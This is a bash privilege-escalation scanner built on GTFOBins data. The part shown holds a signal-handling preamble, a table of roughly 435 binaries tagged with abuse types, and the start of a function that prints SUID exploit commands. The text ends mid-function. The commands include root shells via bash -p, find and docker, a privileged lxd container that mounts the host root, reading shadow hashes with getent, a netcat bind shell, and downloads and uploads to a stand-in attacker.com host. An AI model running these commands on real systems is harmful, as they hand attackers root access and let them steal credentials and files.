#!/bin/bash
# GTFOBins Auto-Checker + Extended Linux Privilege Escalation Scanner
# Checks: SUID, SGID, capabilities, sudo, cron, PATH hijack, kernel,
#          docker/lxd groups, NFS, /etc/passwd+shadow, systemd, credentials,
#          LD_PRELOAD, internal services, writable /etc, .service files
# Data: GTFOBins (https://gtfobins.github.io/) — 435 binaries
# Generated: 2026-11-06 | Extended: 2026-11-11

# A shell started by a daemon can inherit an ignored SIGPIPE, which bash cannot
# reset; every "| head" then prints write errors. Start once more with it reset.
if [ -z "$GTFO_SIGPIPE" ] && [ -r /proc/$$/status ]; then
    _sigign=$(awk '/^SigIgn:/{print $2}' /proc/$$/status 2>/dev/null)
    case "$_sigign" in
        *[13579bdfBDF]???)
            GTFO_SIGPIPE=1; export GTFO_SIGPIPE
            if command -v perl >/dev/null 2>&1; then
                exec perl -e '$SIG{PIPE}="DEFAULT"; exec @ARGV' bash "$0" "$@"
            elif command -v python3 >/dev/null 2>&1; then
                exec python3 -c 'import os,signal,sys; signal.signal(signal.SIGPIPE,signal.SIG_DFL); os.execvp(sys.argv[1],sys.argv[1:])' bash "$0" "$@"
            elif command -v python >/dev/null 2>&1; then
                exec python -c 'import os,signal,sys; signal.signal(signal.SIGPIPE,signal.SIG_DFL); os.execvp(sys.argv[1],sys.argv[1:])' bash "$0" "$@"
            fi ;;
    esac
fi

RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; CYAN='\033[0;36m'; BOLD='\033[1m'; NC='\033[0m'

# ========== SUID LOOKUP ==========
is_suid_exploitable() {
  local b="$1"
  case "$b" in
    R) echo 'shell'; return 0 ;;
    aa-exec) echo 'shell'; return 0 ;;
    ab) echo 'download,upload'; return 0 ;;
    acr) echo 'command'; return 0 ;;
    agetty) echo 'shell'; return 0 ;;
    alpine) echo 'file-read'; return 0 ;;
    apache2) echo 'file-read,file-read'; return 0 ;;
    apt-get) echo 'shell,shell'; return 0 ;;
    ar) echo 'file-read'; return 0 ;;
    aria2c) echo 'command,command,download,file-read'; return 0 ;;
    arj) echo 'file-read,file-write'; return 0 ;;
    arp) echo 'file-read'; return 0 ;;
    as) echo 'file-read'; return 0 ;;
    ascii-xfr) echo 'file-read'; return 0 ;;
    ash) echo 'file-write,shell'; return 0 ;;
    aspell) echo 'file-read,file-read'; return 0 ;;
    asterisk) echo 'shell'; return 0 ;;
    atobm) echo 'file-read'; return 0 ;;
    aws) echo 'file-read'; return 0 ;;
    base32) echo 'file-read'; return 0 ;;
    base64) echo 'file-read'; return 0 ;;
    basenc) echo 'file-read'; return 0 ;;
    basez) echo 'file-read'; return 0 ;;
    bash) echo 'download,download,file-read,file-read,file-write,file-write,library-load,reverse-shell,shell,upload,upload'; return 0 ;;
    batcat) echo 'inherit'; return 0 ;;
    bc) echo 'file-read'; return 0 ;;
    bconsole) echo 'file-read'; return 0 ;;
    bridge) echo 'file-read'; return 0 ;;
    busctl) echo 'inherit,shell,shell'; return 0 ;;
    bzip2) echo 'file-read'; return 0 ;;
    cabal) echo 'shell'; return 0 ;;
    cancel) echo 'upload'; return 0 ;;
    capsh) echo 'shell'; return 0 ;;
    cat) echo 'file-read'; return 0 ;;
    chattr) echo 'privilege-escalation'; return 0 ;;
    chmod) echo 'privilege-escalation'; return 0 ;;
    choom) echo 'shell'; return 0 ;;
    chown) echo 'privilege-escalation'; return 0 ;;
    chroot) echo 'shell'; return 0 ;;
    chrt) echo 'shell'; return 0 ;;
    clamscan) echo 'file-read'; return 0 ;;
    clisp) echo 'shell'; return 0 ;;
    cmp) echo 'file-read'; return 0 ;;
    cobc) echo 'shell'; return 0 ;;
    column) echo 'file-read'; return 0 ;;
    comm) echo 'file-read'; return 0 ;;
    cp) echo 'file-read,file-write,privilege-escalation,privilege-escalation'; return 0 ;;
    cpio) echo 'file-read,file-read,file-write'; return 0 ;;
    cpulimit) echo 'shell'; return 0 ;;
    crash) echo 'inherit'; return 0 ;;
    csh) echo 'file-write,shell'; return 0 ;;
    csplit) echo 'file-read,file-write'; return 0 ;;
    csvtool) echo 'file-read,file-write,shell'; return 0 ;;
    ctr) echo 'shell'; return 0 ;;
    cupsfilter) echo 'file-read'; return 0 ;;
    curl) echo 'download,file-read,file-write,library-load,upload,upload,upload'; return 0 ;;
    cut) echo 'file-read'; return 0 ;;
    dash) echo 'file-write,shell'; return 0 ;;
    date) echo 'file-read'; return 0 ;;
    dc) echo 'shell'; return 0 ;;
    dd) echo 'file-read,file-write'; return 0 ;;
    debugfs) echo 'shell'; return 0 ;;
    dialog) echo 'file-read'; return 0 ;;
    diff) echo 'file-read,file-read'; return 0 ;;
    dig) echo 'file-read'; return 0 ;;
    distcc) echo 'shell'; return 0 ;;
    dmesg) echo 'file-read,inherit'; return 0 ;;
    dmsetup) echo 'shell'; return 0 ;;
    dnsmasq) echo 'command'; return 0 ;;
    docker) echo 'file-read,file-write,shell,shell'; return 0 ;;
    dos2unix) echo 'file-read,file-write'; return 0 ;;
    dosbox) echo 'file-read,file-read,file-write'; return 0 ;;
    dpkg) echo 'inherit'; return 0 ;;
    dvips) echo 'shell'; return 0 ;;
    easyrsa) echo 'shell'; return 0 ;;
    ed) echo 'file-read,file-write,shell'; return 0 ;;
    efax) echo 'file-read'; return 0 ;;
    egrep) echo 'file-read'; return 0 ;;
    elvish) echo 'file-read,file-write,shell'; return 0 ;;
    enscript) echo 'shell'; return 0 ;;
    env) echo 'shell'; return 0 ;;
    eqn) echo 'file-read'; return 0 ;;
    espeak) echo 'file-read'; return 0 ;;
    ex) echo 'inherit,shell'; return 0 ;;
    expand) echo 'file-read'; return 0 ;;
    expect) echo 'file-read,shell'; return 0 ;;
    fastfetch) echo 'command,file-read,shell'; return 0 ;;
    ffmpeg) echo 'library-load'; return 0 ;;
    fgrep) echo 'file-read'; return 0 ;;
    file) echo 'file-read,file-read'; return 0 ;;
    find) echo 'file-read,file-write,shell'; return 0 ;;
    finger) echo 'download,upload'; return 0 ;;
    fish) echo 'shell'; return 0 ;;
    flock) echo 'shell'; return 0 ;;
    fmt) echo 'file-read,file-read'; return 0 ;;
    fold) echo 'file-read'; return 0 ;;
    forge) echo 'shell'; return 0 ;;
    fping) echo 'file-read'; return 0 ;;
    ftp) echo 'download,shell,upload'; return 0 ;;
    fzf) echo 'command,shell'; return 0 ;;
    gawk) echo 'bind-shell,file-read,file-write,reverse-shell,shell'; return 0 ;;
    gcloud) echo 'inherit'; return 0 ;;
    gcore) echo 'file-read'; return 0 ;;
    gdb) echo 'file-write'; return 0 ;;
    genie) echo 'shell'; return 0 ;;
    genisoimage) echo 'file-read,file-read'; return 0 ;;
    getent) echo 'privilege-escalation'; return 0 ;;
    ginsh) echo 'shell'; return 0 ;;
    git) echo 'file-read,file-write,shell'; return 0 ;;
    gnuplot) echo 'shell'; return 0 ;;
    grep) echo 'file-read'; return 0 ;;
    gtester) echo 'file-write,shell'; return 0 ;;
    guile) echo 'shell'; return 0 ;;
    gzip) echo 'file-read'; return 0 ;;
    head) echo 'file-read'; return 0 ;;
    hexdump) echo 'file-read'; return 0 ;;
    hg) echo 'shell'; return 0 ;;
    highlight) echo 'file-read'; return 0 ;;
    hping3) echo 'shell'; return 0 ;;
    iconv) echo 'file-read,file-write'; return 0 ;;
    iftop) echo 'shell'; return 0 ;;
    install) echo 'privilege-escalation'; return 0 ;;
    ionice) echo 'shell'; return 0 ;;
    ip) echo 'file-read,shell'; return 0 ;;
    ispell) echo 'shell'; return 0 ;;
    joe) echo 'shell'; return 0 ;;
    join) echo 'file-read'; return 0 ;;
    jq) echo 'file-read'; return 0 ;;
    jrunscript) echo 'shell'; return 0 ;;
    julia) echo 'download,file-read,file-write,reverse-shell,shell'; return 0 ;;
    ksshell) echo 'file-read'; return 0 ;;
    kubectl) echo 'upload'; return 0 ;;
    last) echo 'file-read'; return 0 ;;
    latex) echo 'file-read,file-write,shell'; return 0 ;;
    ld.so) echo 'shell'; return 0 ;;
    ldconfig) echo 'library-load'; return 0 ;;
    less) echo 'file-read,file-read,file-write,inherit,shell'; return 0 ;;
    lftp) echo 'shell'; return 0 ;;
    links) echo 'file-read'; return 0 ;;
    logrotate) echo 'file-read,file-write'; return 0 ;;
    logsave) echo 'shell'; return 0 ;;
    look) echo 'file-read'; return 0 ;;
    lp) echo 'upload'; return 0 ;;
    ltrace) echo 'file-read'; return 0 ;;
    lua) echo 'bind-shell,download,file-read,file-write,reverse-shell,shell,upload'; return 0 ;;
    lxd) echo 'shell,shell'; return 0 ;;
    m4) echo 'command,file-read,shell'; return 0 ;;
    mail) echo 'shell,shell'; return 0 ;;
    make) echo 'file-read,file-write,shell'; return 0 ;;
    man) echo 'file-read,inherit,shell'; return 0 ;;
    mawk) echo 'file-read,file-write,shell'; return 0 ;;
    minicom) echo 'shell,shell'; return 0 ;;
    more) echo 'file-read,shell'; return 0 ;;
    mosquitto) echo 'file-read'; return 0 ;;
    msgattrib) echo 'file-read'; return 0 ;;
    msgcat) echo 'file-read'; return 0 ;;
    msgconv) echo 'file-read'; return 0 ;;
    msgfilter) echo 'file-read,shell'; return 0 ;;
    msgmerge) echo 'file-read'; return 0 ;;
    msguniq) echo 'file-read'; return 0 ;;
    multitime) echo 'shell'; return 0 ;;
    mv) echo 'file-write,privilege-escalation'; return 0 ;;
    mysql) echo 'library-load,shell'; return 0 ;;
    nano) echo 'file-read,file-write,shell,shell'; return 0 ;;
    nasm) echo 'file-read'; return 0 ;;
    nc) echo 'bind-shell,download,download,reverse-shell,upload,upload'; return 0 ;;
    ncdu) echo 'shell'; return 0 ;;
    ncftp) echo 'shell'; return 0 ;;
    nginx) echo 'library-load'; return 0 ;;
    nice) echo 'shell'; return 0 ;;
    nl) echo 'file-read'; return 0 ;;
    nm) echo 'file-read'; return 0 ;;
    nmap) echo 'file-read,file-write'; return 0 ;;
    node) echo 'bind-shell,download,file-read,file-write,reverse-shell,shell,upload'; return 0 ;;
    nohup) echo 'command,shell'; return 0 ;;
    nsenter) echo 'shell'; return 0 ;;
    ntpdate) echo 'file-read'; return 0 ;;
    octave) echo 'file-read,file-write,shell'; return 0 ;;
    od) echo 'file-read'; return 0 ;;
    opencode) echo 'command'; return 0 ;;
    openssl) echo 'download,file-read,file-write,file-write,library-load,reverse-shell,upload'; return 0 ;;
    openvpn) echo 'file-read,shell'; return 0 ;;
    pandoc) echo 'file-read,file-write'; return 0 ;;
    paste) echo 'file-read'; return 0 ;;
    pax) echo 'file-read'; return 0 ;;
    pdflatex) echo 'file-read,file-write,shell'; return 0 ;;
    pdftex) echo 'shell'; return 0 ;;
    perf) echo 'shell'; return 0 ;;
    perl) echo 'file-read'; return 0 ;;
    pexec) echo 'shell'; return 0 ;;
    pg) echo 'file-read,shell'; return 0 ;;
    php) echo 'command,command,command,download,file-read,file-write,reverse-shell,shell,shell,shell,shell,upload'; return 0 ;;
    pic) echo 'file-read,shell'; return 0 ;;
    pidstat) echo 'shell'; return 0 ;;
    plymouth) echo 'shell'; return 0 ;;
    pr) echo 'file-read'; return 0 ;;
    psftp) echo 'shell'; return 0 ;;
    psql) echo 'inherit,shell'; return 0 ;;
    ptx) echo 'file-read'; return 0 ;;
    python) echo 'download,file-read,file-write,library-load,reverse-shell,shell,upload,upload'; return 0 ;;
    qpdf) echo 'file-read'; return 0 ;;
    rc) echo 'shell'; return 0 ;;
    readelf) echo 'file-read'; return 0 ;;
    redis) echo 'file-write'; return 0 ;;
    restic) echo 'command,command,shell,shell,upload'; return 0 ;;
    rev) echo 'file-read'; return 0 ;;
    rlogin) echo 'upload'; return 0 ;;
    rlwrap) echo 'file-write,shell'; return 0 ;;
    rsync) echo 'shell'; return 0 ;;
    rtorrent) echo 'shell'; return 0 ;;
    run-parts) echo 'shell,shell'; return 0 ;;
    runscript) echo 'shell'; return 0 ;;
    sash) echo 'shell'; return 0 ;;
    scanmem) echo 'shell'; return 0 ;;
    scp) echo 'download,shell,shell,upload'; return 0 ;;
    script) echo 'file-write,shell'; return 0 ;;
    scrot) echo 'shell'; return 0 ;;
    sed) echo 'file-read,file-write,shell,shell'; return 0 ;;
    setarch) echo 'shell'; return 0 ;;
    setcap) echo 'privilege-escalation'; return 0 ;;
    setfacl) echo 'privilege-escalation'; return 0 ;;
    setlock) echo 'shell'; return 0 ;;
    sftp) echo 'download,shell,upload'; return 0 ;;
    shred) echo 'file-write'; return 0 ;;
    shuf) echo 'file-read,file-write'; return 0 ;;
    slsh) echo 'shell'; return 0 ;;
    socat) echo 'bind-shell,download,file-read,file-write,reverse-shell,shell,upload'; return 0 ;;
    socket) echo 'bind-shell,reverse-shell'; return 0 ;;
    soelim) echo 'file-read'; return 0 ;;
    softlimit) echo 'shell'; return 0 ;;
    sort) echo 'file-read,file-write'; return 0 ;;
    split) echo 'file-read,file-write,shell'; return 0 ;;
    sqlite3) echo 'file-read,file-write,shell'; return 0 ;;
    ss) echo 'file-read'; return 0 ;;
    ssh) echo 'download,file-read,shell,upload'; return 0 ;;
    ssh-agent) echo 'shell'; return 0 ;;
    ssh-keygen) echo 'library-load'; return 0 ;;
    ssh-keyscan) echo 'file-read'; return 0 ;;
    sshpass) echo 'shell'; return 0 ;;
    start-stop-daemon) echo 'shell'; return 0 ;;
    stdbuf) echo 'shell'; return 0 ;;
    strace) echo 'shell'; return 0 ;;
    strings) echo 'file-read'; return 0 ;;
    sysctl) echo 'command,file-read'; return 0 ;;
    systemctl) echo 'inherit,shell'; return 0 ;;
    tac) echo 'file-read'; return 0 ;;
    tail) echo 'file-read'; return 0 ;;
    tar) echo 'download,file-read,file-write,shell,shell,shell,upload'; return 0 ;;
    task) echo 'shell'; return 0 ;;
    tasksh) echo 'shell'; return 0 ;;
    tbl) echo 'file-read'; return 0 ;;
    tclsh) echo 'library-load,reverse-shell,shell'; return 0 ;;
    tcpdump) echo 'file-write'; return 0 ;;
    tcsh) echo 'file-write,shell'; return 0 ;;
    tdbtool) echo 'shell'; return 0 ;;
    tee) echo 'file-write'; return 0 ;;
    telnet) echo 'reverse-shell,shell'; return 0 ;;
    terraform) echo 'file-read'; return 0 ;;
    tex) echo 'shell'; return 0 ;;
    tftp) echo 'download,upload'; return 0 ;;
    tic) echo 'file-read'; return 0 ;;
    time) echo 'shell'; return 0 ;;
    timeout) echo 'shell'; return 0 ;;
    tmate) echo 'shell'; return 0 ;;
    tmux) echo 'file-read,shell,shell'; return 0 ;;
    troff) echo 'file-read'; return 0 ;;
    ul) echo 'file-read'; return 0 ;;
    unexpand) echo 'file-read'; return 0 ;;
    uniq) echo 'file-read'; return 0 ;;
    unshare) echo 'shell'; return 0 ;;
    unsquashfs) echo 'privilege-escalation'; return 0 ;;
    unzip) echo 'privilege-escalation'; return 0 ;;
    update-alternatives) echo 'file-write'; return 0 ;;
    urlget) echo 'file-read'; return 0 ;;
    uuencode) echo 'file-read'; return 0 ;;
    varnishncsa) echo 'file-write'; return 0 ;;
    vi) echo 'file-read,file-write,shell,shell,shell,shell'; return 0 ;;
    vigr) echo 'inherit'; return 0 ;;
    vim) echo 'file-read,file-write,shell'; return 0 ;;
    vipw) echo 'inherit'; return 0 ;;
    w3m) echo 'file-read'; return 0 ;;
    watch) echo 'shell,shell'; return 0 ;;
    wc) echo 'file-read'; return 0 ;;
    wget) echo 'download,file-read,file-write,shell,upload,upload'; return 0 ;;
    whiptail) echo 'file-read'; return 0 ;;
    whois) echo 'download,upload'; return 0 ;;
    wish) echo 'inherit'; return 0 ;;
    xargs) echo 'file-read,shell,shell,shell'; return 0 ;;
    xdotool) echo 'shell'; return 0 ;;
    xmodmap) echo 'file-read'; return 0 ;;
    xmore) echo 'file-read'; return 0 ;;
    xpad) echo 'file-read'; return 0 ;;
    xxd) echo 'file-read,file-write'; return 0 ;;
    xz) echo 'file-read'; return 0 ;;
    yash) echo 'shell'; return 0 ;;
    zic) echo 'command'; return 0 ;;
    zip) echo 'file-read,shell'; return 0 ;;
    zless) echo 'inherit'; return 0 ;;
    zsh) echo 'download,file-read,file-read,file-write,inherit,reverse-shell,shell,upload'; return 0 ;;
    zsoelim) echo 'file-read'; return 0 ;;
    *) return 1 ;;
  esac
}

get_suid_exploit() {
  local b="$1"
  case "$b" in
    R) echo 'R --no-save -e '\''system("/bin/sh")'\''' ;;
    aa-exec) echo 'aa-exec /bin/sh' ;;
    ab) echo 'ab -v2 http://attacker.com/path/to/input-file' ;;
    acr) echo 'echo -e '\''x:\\n\\t/bin/sh 1>&0 2>&0'\'' >/path/to/temp-file
chmod +x /path/to/temp-file
acr -r ./relative/path/to/temp-file' ;;
    agetty) echo 'agetty -l /bin/sh -o -p -a root tty' ;;
    alpine) echo 'alpine -F /path/to/input-file' ;;
    apache2) echo 'apache2 -f /path/to/input-file' ;;
    apt-get) echo 'echo '\''Dpkg::Pre-Invoke {"/bin/sh;false"}'\'' >/path/to/temp-file
apt-get -y install -c /path/to/temp-file sl' ;;
    ar) echo 'ar r /path/to/output-file /path/to/input-file
ar p /path/to/output-file' ;;
    aria2c) echo 'echo /path/to/command >/path/to/temp-file
chmod +x /path/to/temp-file
aria2c --on-download-error=/path/to/temp-file http://some-invalid-domain' ;;
    arj) echo 'arj a /path/to/output-file /path/to/input-file
arj p /path/to/output-file' ;;
    arp) echo 'arp -v -f /path/to/input-file' ;;
    as) echo 'as @/path/to/input-file' ;;
    ascii-xfr) echo 'ascii-xfr -ns /path/to/input-file' ;;
    ash) echo 'ash -p' ;;
    aspell) echo 'aspell -c /path/to/input-file' ;;
    asterisk) echo 'asterisk -r
!/bin/sh' ;;
    atobm) echo 'atobm /path/to/input-file' ;;
    aws) echo 'aws ec2 describe-instances --filter file:///path/to/input-file' ;;
    base32) echo 'base32 /path/to/input-file | base32 --decode' ;;
    base64) echo 'base64 /path/to/input-file | base64 --decode' ;;
    basenc) echo 'basenc --base64 /path/to/input-file | basenc -d --base64' ;;
    basez) echo 'basez /path/to/input-file | basez --decode' ;;
    bash) echo 'bash -p' ;;
    batcat) echo 'batcat --paging always /etc/hosts' ;;
    bc) echo 'bc -s /path/to/input-file
quit' ;;
    bconsole) echo 'bconsole -c /path/to/file-input' ;;
    bridge) echo 'bridge -b /path/to/input-file' ;;
    busctl) echo 'busctl set-property org.freedesktop.systemd1 /org/freedesktop/systemd1 org.freedesktop.systemd1.Manager LogLevel s debug --address=unixexec:path=/bin/sh,argv1=-pc,argv2='\''/bin/sh -p -i 0<&2 1>&2'\''' ;;
    bzip2) echo 'bzip2 -c /path/to/input-file | bzip2 -d' ;;
    cabal) echo 'cabal exec --project-file=/dev/null -- /bin/sh -p' ;;
    cancel) echo 'cancel -h attacker.com:12345 -u DATA' ;;
    capsh) echo 'capsh --gid=0 --uid=0 --' ;;
    cat) echo 'cat /path/to/input-file' ;;
    chattr) echo 'chattr +i /path/to/input-file' ;;
    chmod) echo 'chmod 6777 /path/to/input-file' ;;
    choom) echo 'choom -n 0 -- /bin/sh -p' ;;
    chown) echo 'chown $(id -un):$(id -gn) /path/to/input-file' ;;
    chroot) echo 'chroot / /bin/sh -p' ;;
    chrt) echo 'chrt 1 /bin/sh -p' ;;
    clamscan) echo 'touch x.yara
clamscan --no-summary -d x.yara -f /path/to/input-file 2>&1 | sed -nE '\''s/^(.*): No such file or directory$/\\1/p'\''' ;;
    clisp) echo 'clisp -x '\''(ext:run-shell-command "/bin/sh")(ext:exit)'\''' ;;
    cmp) echo 'cmp /path/to/input-file /dev/zero -b -l' ;;
    cobc) echo 'echo '\''CALL "SYSTEM" USING "/bin/sh".'\'' >/path/to/temp-file
cobc -xFj --frelax-syntax-checks /path/to/temp-file' ;;
    column) echo 'column /path/to/input-file' ;;
    comm) echo 'comm /path/to/input-file /dev/null' ;;
    cp) echo 'cp /path/to/input-file /dev/stdout' ;;
    cpio) echo 'echo /path/to/input-file | cpio -o' ;;
    cpulimit) echo 'cpulimit -l 100 -f -- /bin/sh -p' ;;
    crash) echo 'crash -h' ;;
    csh) echo 'csh -b' ;;
    csplit) echo 'csplit /path/to/input-file 1
cat xx01' ;;
    csvtool) echo 'csvtool call '\''/bin/sh;false'\'' /etc/hosts' ;;
    ctr) echo 'ctr run --rm --mount type=bind,src=/,dst=/,options=rbind -t docker.io/library/alpine:latest x' ;;
    cupsfilter) echo 'cupsfilter -i application/octet-stream -m application/octet-stream /path/to/input-file' ;;
    curl) echo 'curl http://attacker.com/path/to/input-file -o /path/to/output-file' ;;
    cut) echo 'cut -d '\'''\'' -f1 /path/to/input-file' ;;
    dash) echo 'dash' ;;
    date) echo 'date -f /path/to/input-file' ;;
    dc) echo 'dc -e '\''!/bin/sh'\''' ;;
    dd) echo 'dd if=/path/to/input-file' ;;
    debugfs) echo 'debugfs
!/bin/sh' ;;
    dialog) echo 'dialog --textbox /path/to/input-file 0 0' ;;
    diff) echo 'diff --line-format=%L /dev/null /path/to/input-file' ;;
    dig) echo 'dig -f /path/to/input-file' ;;
    distcc) echo 'distcc /bin/sh -p' ;;
    dmesg) echo 'dmesg -rF /path/to/input-file' ;;
    dmsetup) echo 'dmsetup create base <<EOF
0 3534848 linear /dev/loop0 94208
EOF
dmsetup ls --exec '\''/bin/sh -p -s'\''' ;;
    dnsmasq) echo 'dnsmasq --conf-script='\''/path/to/command 1>&2'\''' ;;
    docker) echo 'docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/sh' ;;
    dos2unix) echo 'dos2unix -f -O /path/to/input-file' ;;
    dosbox) echo 'dosbox -c '\''mount c /'\'' -c '\''type c:\\path\\to\\input'\''' ;;
    dpkg) echo 'dpkg -l' ;;
    dvips) echo 'dvips -R0 texput.dvi' ;;
    easyrsa) echo 'echo '\''set_var X "$(/bin/sh 1>&0)"'\'' >/path/to/temp-file
easyrsa --vars=/path/to/temp-file' ;;
    ed) echo 'ed
!/bin/sh
q' ;;
    efax) echo 'efax -d /path/to/input-file' ;;
    egrep) echo 'grep '\'''\'' /path/to/input-file' ;;
    elvish) echo 'elvish' ;;
    enscript) echo 'enscript /dev/null -qo /dev/null -I '\''/bin/sh >&2'\''' ;;
    env) echo 'env /bin/sh -p' ;;
    eqn) echo 'eqn /path/to/input-file' ;;
    espeak) echo 'espeak -qXf /path/to/input-file' ;;
    ex) echo 'ex -c '\'':!/bin/sh'\''' ;;
    expand) echo 'expand /path/to/input-file' ;;
    expect) echo 'expect -c '\''spawn /bin/sh -p;interact'\''' ;;
    fastfetch) echo 'echo '\''{"modules":[{"type":"command","key":"x","text":"exec /bin/sh 1>&0 2>&0"}]}'\'' >/path/to/temp-file.jsonc
fastfetch -c /path/to/temp-file.jsonc' ;;
    ffmpeg) echo 'ffmpeg -f lavfi -i anullsrc -af ladspa=file=/path/to/lib.so /path/to/temp-file.wav
reset^J' ;;
    fgrep) echo 'grep '\'''\'' /path/to/input-file' ;;
    file) echo 'file -f /path/to/input-file' ;;
    find) echo 'find . -exec /bin/sh -p \\; -quit' ;;
    finger) echo 'finger x@attacker.com' ;;
    fish) echo 'fish' ;;
    flock) echo 'flock -u / /bin/sh -p' ;;
    fmt) echo 'fmt -pNON_EXISTING_PREFIX /path/to/input-file' ;;
    fold) echo 'fold -w999 /path/to/input-file' ;;
    forge) echo 'echo '\''#!/bin/sh'\'' >/path/to/temp-file
echo -e "/bin/sh <$(tty) >$(tty) 2>$(tty)" >>/path/to/temp-file
chmod +x /path/to/temp-file
forge build --use /path/to/temp-file' ;;
    fping) echo 'fping -f /path/to/input-file' ;;
    ftp) echo 'ftp
!/bin/sh' ;;
    fzf) echo 'fzf --bind '\''enter:execute(/bin/sh)'\''' ;;
    gawk) echo 'gawk '\''BEGIN {system("/bin/sh")}'\''' ;;
    gcloud) echo 'gcloud help' ;;
    gcore) echo 'gcore $PID' ;;
    gdb) echo 'gdb -nx -ex '\''dump value /path/to/output-file "DATA"'\'' -ex quit' ;;
    genie) echo 'genie -c '\''/bin/sh'\''' ;;
    genisoimage) echo 'genisoimage -q -o - /path/to/input-file' ;;
    getent) echo 'getent shadow' ;;
    ginsh) echo 'ginsh
!/bin/sh' ;;
    git) echo 'ln -s /bin/sh git-x
git --exec-path=. x -p' ;;
    gnuplot) echo 'gnuplot -e '\''system("/bin/sh 1>&0")'\''' ;;
    grep) echo 'grep '\'''\'' /path/to/input-file' ;;
    gtester) echo 'echo '\''#!/bin/sh -p'\'' >/path/to/temp-file
echo '\''exec /bin/sh -p 0<&1'\'' >>/path/to/temp-file
chmod +x /path/to/temp-file
gtester -q /path/to/temp-file' ;;
    guile) echo 'guile -c '\''(system "/bin/sh")'\''' ;;
    gzip) echo 'gzip -c /path/to/input-file | gzip -d' ;;
    head) echo 'head -c-0 /path/to/input-file' ;;
    hexdump) echo 'hd /path/to/input-file' ;;
    hg) echo 'hg --config alias.x='\''!/bin/sh'\'' x' ;;
    highlight) echo 'highlight --no-doc --failsafe /path/to/input-file' ;;
    hping3) echo 'hping3
/bin/sh -p' ;;
    iconv) echo 'iconv -f 8859_1 -t 8859_1 /path/to/input-file' ;;
    iftop) echo 'iftop
!/bin/sh' ;;
    install) echo 'install -m 6777 /path/to/input-file /path/to/output-dir/' ;;
    ionice) echo 'ionice /bin/sh -p' ;;
    ip) echo 'ip netns add foo
ip netns exec foo /bin/sh -p
ip netns delete foo' ;;
    ispell) echo 'ispell /etc/hosts
!/bin/sh -p' ;;
    joe) echo 'joe
^K!/bin/sh' ;;
    join) echo 'join -a 2 /dev/null /path/to/input-file' ;;
    jq) echo 'jq -Rr . /path/to/input-file' ;;
    jrunscript) echo 'jrunscript -e '\''exec("/bin/sh -pc $@|sh${IFS}-p _ echo sh -p </dev/tty >/dev/tty 2>/dev/tty")'\''' ;;
    julia) echo 'julia -e '\''run(`/bin/sh -p`)'\''' ;;
    ksshell) echo 'ksshell -i /path/to/input-file' ;;
    kubectl) echo 'kubectl proxy --address=0.0.0.0 --port=12345 --www=/path/to/dir/ --www-prefix=/x/' ;;
    last) echo 'last -a -f /path/to/input-file' ;;
    latex) echo 'latex --shell-escape '\''\\immediate\\write18{/bin/sh}'\''' ;;
    ld.so) echo '/path/to/ld.so /bin/sh -p' ;;
    ldconfig) echo 'echo /path/to/temp-dir/ >/path/to/temp-file
ldconfig -f /path/to/temp-file
ping' ;;
    less) echo 'less /etc/hosts
!/bin/sh' ;;
    lftp) echo 'lftp -c '\''!/bin/sh'\''' ;;
    links) echo 'links /path/to/input-file' ;;
    logrotate) echo 'logrotate /path/to/input-file' ;;
    logsave) echo 'logsave /dev/null /bin/sh -i -p' ;;
    look) echo 'look '\'''\'' /path/to/input-file' ;;
    lp) echo 'lp /path/to/input-file -h attacker.com' ;;
    ltrace) echo 'ltrace -F /path/to/input-file /dev/null' ;;
    lua) echo 'lua -e '\''os.execute("/bin/sh")'\''' ;;
    lxd) echo 'lxc init ubuntu:16.04 x -c security.privileged=true
lxc config device add x x disk source=/ path=/mnt/ recursive=true
lxc start x
lxc exec x /bin/sh' ;;
    m4) echo 'echo '\''esyscmd(/bin/sh 0<&2 1>&2)'\'' | m4' ;;
    mail) echo 'mail --exec='\''!/bin/sh'\''' ;;
    make) echo 'make --eval='\''$(shell /bin/sh 1>&0)'\'' .' ;;
    man) echo 'man '\''-H/bin/sh #'\'' man' ;;
    mawk) echo 'mawk '\''BEGIN {system("/bin/sh")}'\''' ;;
    minicom) echo 'minicom -D /dev/null' ;;
    more) echo 'more /etc/hosts
!/bin/sh' ;;
    mosquitto) echo 'mosquitto -c /path/to/input-file' ;;
    msgattrib) echo 'msgattrib -P /path/to/input-file' ;;
    msgcat) echo 'msgcat -P /path/to/input-file' ;;
    msgconv) echo 'msgconv -P /path/to/input-file' ;;
    msgfilter) echo 'echo x | msgfilter -P /bin/sh -p -c '\''/bin/sh -p 0<&2 1>&2; kill $PPID'\''' ;;
    msgmerge) echo 'msgmerge -P /path/to/input-file /dev/null' ;;
    msguniq) echo 'msguniq -P /path/to/input-file' ;;
    multitime) echo 'multitime /bin/sh -p' ;;
    mv) echo 'echo DATA >/path/to/temp-file
mv /path/to/temp-file /path/to/output-file' ;;
    mysql) echo 'mysql -e '\''\\! /bin/sh'\''' ;;
    nano) echo 'nano
^R^X
reset; sh 1>&0 2>&0' ;;
    nasm) echo 'nasm -@ /path/to/input-file' ;;
    nc) echo 'nc -l -p 12345 -e /bin/sh' ;;
    ncdu) echo 'ncdu
b' ;;
    ncftp) echo 'ncftp
!/bin/sh -p' ;;
    nginx) echo 'cat >/path/to/temp-file <<EOF
load_module /path/to/lib.so;
EOF

nginx -t -c /path/to/temp-file' ;;
    nice) echo 'nice /bin/sh -p' ;;
    nl) echo 'nl -bn -w1 -s '\'''\'' /path/to/input-file' ;;
    nm) echo 'nm /path/to/input-file' ;;
    nmap) echo 'nmap -iL /path/to/input-file' ;;
    node) echo 'node -e '\''require("child_process").spawn("/bin/sh", ["-p"], {stdio: [0, 1, 2]})'\''' ;;
    nohup) echo 'nohup /bin/sh -p -c '\''/bin/sh -p </dev/tty >/dev/tty 2>/dev/tty'\''' ;;
    nsenter) echo 'nsenter /bin/sh -p' ;;
    ntpdate) echo 'ntpdate -a x -k /path/to/input-file -d localhost' ;;
    octave) echo 'octave-cli --eval '\''system("/bin/sh")'\''' ;;
    od) echo 'od -An -c -w999 /path/to/input-file' ;;
    opencode) echo 'opencode
! /path/to/command' ;;
    openssl) echo 'openssl s_client -quiet -connect attacker.com:12345 >/path/to/output-file' ;;
    openvpn) echo 'openvpn --dev null --script-security 2 --up '\''/bin/sh -p -s'\''' ;;
    pandoc) echo 'pandoc -t plain /path/to/input-file' ;;
    paste) echo 'paste /path/to/input-file' ;;
    pax) echo 'pax -w /path/to/input-file | tar -xO' ;;
